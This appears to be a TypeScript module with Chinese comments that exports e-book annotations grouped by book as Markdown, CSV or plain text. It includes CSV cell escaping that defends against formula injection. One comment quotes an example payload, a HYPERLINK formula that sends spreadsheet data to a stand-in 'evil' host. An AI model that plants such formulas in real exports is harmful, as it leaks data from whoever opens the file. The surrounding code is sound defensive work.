import type { Annotation } from './api'

/**
 * 批注导出：三种落点，各有各的用处。
 *
 * - **Markdown** 归档用。保留书名层级，引用块放原文、加粗放想法，
 *   拿普通编辑器或笔记软件打开都能看。
 * - **CSV** 进表格用。一条一行、列固定，能直接排序筛选。
 * - **纯文本** 粘贴用。不排版，就是句子，丢进聊天框不会被 Markdown 记号污染。
 *
 * 三份渲染都从**同一个列表**出发，只有排版不同 —— 这样「导出多少条」
 * 在三种格式下永远一致，不会出现「Markdown 有 12 条、CSV 却只有 11 条」。
 */

export type ExportFormat = 'markdown' | 'csv' | 'text'

export interface AnnotationGroup {
  bookId: number
  title: string
  format: string
  items: Annotation[]
}

/**
 * 按书分组，顺序沿用列表给的原序（后端已按创建时间倒序）。
 * 于是「最近划过笔记的书」排在最前，组内也是最近的在前 ——
 * 导出文件的开头就是最后读的那本，跟人回忆的顺序一致。
 */
export function groupByBook(list: Annotation[]): AnnotationGroup[] {
  const map = new Map<number, AnnotationGroup>()
  for (const item of list) {
    let group = map.get(item.bookId)
    if (!group) {
      group = { bookId: item.bookId, title: item.bookTitle, format: item.bookFormat, items: [] }
      map.set(item.bookId, group)
    }
    group.items.push(item)
  }
  return [...map.values()]
}

const pad = (n: number) => String(n).padStart(2, '0')

/** 日期一律手写格式化，不用 toLocaleDateString —— 导出文件不该随系统区域变样 */
function dayOf(ms: number): string {
  const d = new Date(ms)
  return `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())}`
}

function stampOf(ms: number): string {
  const d = new Date(ms)
  return `${dayOf(ms)} ${pad(d.getHours())}:${pad(d.getMinutes())}`
}

/** 章节名拿不到就退回百分比 —— 比空着强，至少知道读到哪了 */
function whereOf(a: Annotation): string {
  return a.chapter?.trim() || `${Math.round(a.percent * 100)}%`
}

function kindOf(a: Annotation): string {
  const highlighted = !!a.color
  const noted = !!a.note?.trim()
  if (highlighted && noted) return '高亮 + 想法'
  return highlighted ? '高亮' : '想法'
}

/** 引用块里每一行都要带 `>`，否则第二行会漏到引用外面去 */
function quote(text: string): string {
  return text
    .split(/\r?\n/)
    .map((line) => (line ? `> ${line}` : '>'))
    .join('\n')
}

function toMarkdown(list: Annotation[]): string {
  const groups = groupByBook(list)
  const out: string[] = ['# 读书笔记', '']
  out.push(`共 ${list.length} 条，来自 ${groups.length} 本书 · 导出于 ${stampOf(Date.now())}`)

  for (const group of groups) {
    out.push('', '---', '')
    out.push(`## ${group.title}`, '')
    out.push(`*${group.format.toUpperCase()} · ${group.items.length} 条*`)

    for (const a of group.items) {
      const excerpt = a.excerpt.trim()
      const note = a.note?.trim() ?? ''
      out.push('')
      if (excerpt) {
        out.push(quote(excerpt))
        // 引用块后面**必须空一行**：Markdown 的「惰性延续」会把紧跟其后的
        // 非引用行并进引用块里，想法就莫名其妙变成引文的一部分了。
        if (note) out.push('')
      }
      if (note) out.push(`**想法**：${note}`)
      out.push('')
      out.push(`*${whereOf(a)} · ${dayOf(a.createdAt)}*`)
    }
  }

  return `${out.join('\n')}\n`
}

/**
 * CSV 字段转义：含逗号、引号、换行的字段必须整体加引号，
 * 内部的引号再翻倍。少这一步，一句带逗号的想法就会把整行列数冲乱。
 *
 * ⚠️ 还要挡**公式注入**：字段内容来自书正文与用户输入，属外部可控。
 * 一个以 `=` / `+` / `-` / `@` / 制表符 / 回车开头的单元格，
 * Excel / WPS / LibreOffice 打开时会当公式执行（`=HYPERLINK("http://evil/"&A1)`
 * 能借阅读者的机器发请求、能读本地文件）。这是 CSV 交换格式的固有问题，
 * 只能在导出侧堵 —— 规范没有「转义公式」的机制，加引号**也挡不住**。
 *
 * 做法：在前面补一个单引号（Excel 认它当「这是文本」），或前置一个制表符。
 * 用单引号是因为它在所有主流表格软件里都是标准的文本前缀，且不改变可见内容。
 */
function cell(value: string): string {
  // 先判「危险首字符」：只看第一个字符，空白也算（Excel 会跳过前导空白再判公式）
  const dangerous = /^[=+\-@\t\r]/.test(value)
  const escaped = /[",\r\n]/.test(value) ? `"${value.replace(/"/g, '""')}"` : value
  return dangerous ? `'${escaped}` : escaped
}

function toCsv(list: Annotation[]): string {
  const head = ['书名', '格式', '章节', '位置', '类型', '原文', '想法', '创建时间']
  const rows = list.map((a) =>
    [
      a.bookTitle,
      a.bookFormat.toUpperCase(),
      a.chapter ?? '',
      `${(a.percent * 100).toFixed(1)}%`,
      kindOf(a),
      a.excerpt,
      a.note ?? '',
      stampOf(a.createdAt),
    ]
      .map(cell)
      .join(','),
  )
  // BOM 是必须的：没有它 Excel 会拿系统 ANSI 码页去解这几列中文，
  // 打开就是满屏乱码，而用户只会得出「导出的东西是坏的」这个结论。
  // 行尾用 CRLF，也是 CSV 的老规矩（Excel 对 LF 的兼容时好时坏）。
  return `\ufeff${[head.map(cell).join(','), ...rows].join('\r\n')}\r\n`
}

function toText(list: Annotation[]): string {
  const out: string[] = []

  for (const group of groupByBook(list)) {
    out.push(`《${group.title}》`, '')
    for (const a of group.items) {
      const where = whereOf(a)
      if (a.excerpt.trim()) {
        for (const line of a.excerpt.trim().split(/\r?\n/)) out.push(`  ${line}`)
      }
      if (a.note?.trim()) {
        for (const line of a.note.trim().split(/\r?\n/)) out.push(`  → ${line}`)
      }
      out.push(`  —— ${where} · ${dayOf(a.createdAt)}`, '')
    }
  }

  return `${out.join('\n').trimEnd()}\n`
}

export function renderAnnotations(list: Annotation[], format: ExportFormat): string {
  if (format === 'csv') return toCsv(list)
  if (format === 'text') return toText(list)
  return toMarkdown(list)
}

const EXTENSION: Record<ExportFormat, string> = { markdown: 'md', csv: 'csv', text: 'txt' }

export function extensionOf(format: ExportFormat): string {
  return EXTENSION[format]
}

/** 默认文件名带日期，跟 tools/ 下那批导出脚本的 YYMMDD 习惯保持一致 */
export function suggestExportName(format: ExportFormat): string {
  const d = new Date()
  const ymd = `${String(d.getFullYear()).slice(2)}${pad(d.getMonth() + 1)}${pad(d.getDate())}`
  return `批注导出_${ymd}.${EXTENSION[format]}`
}
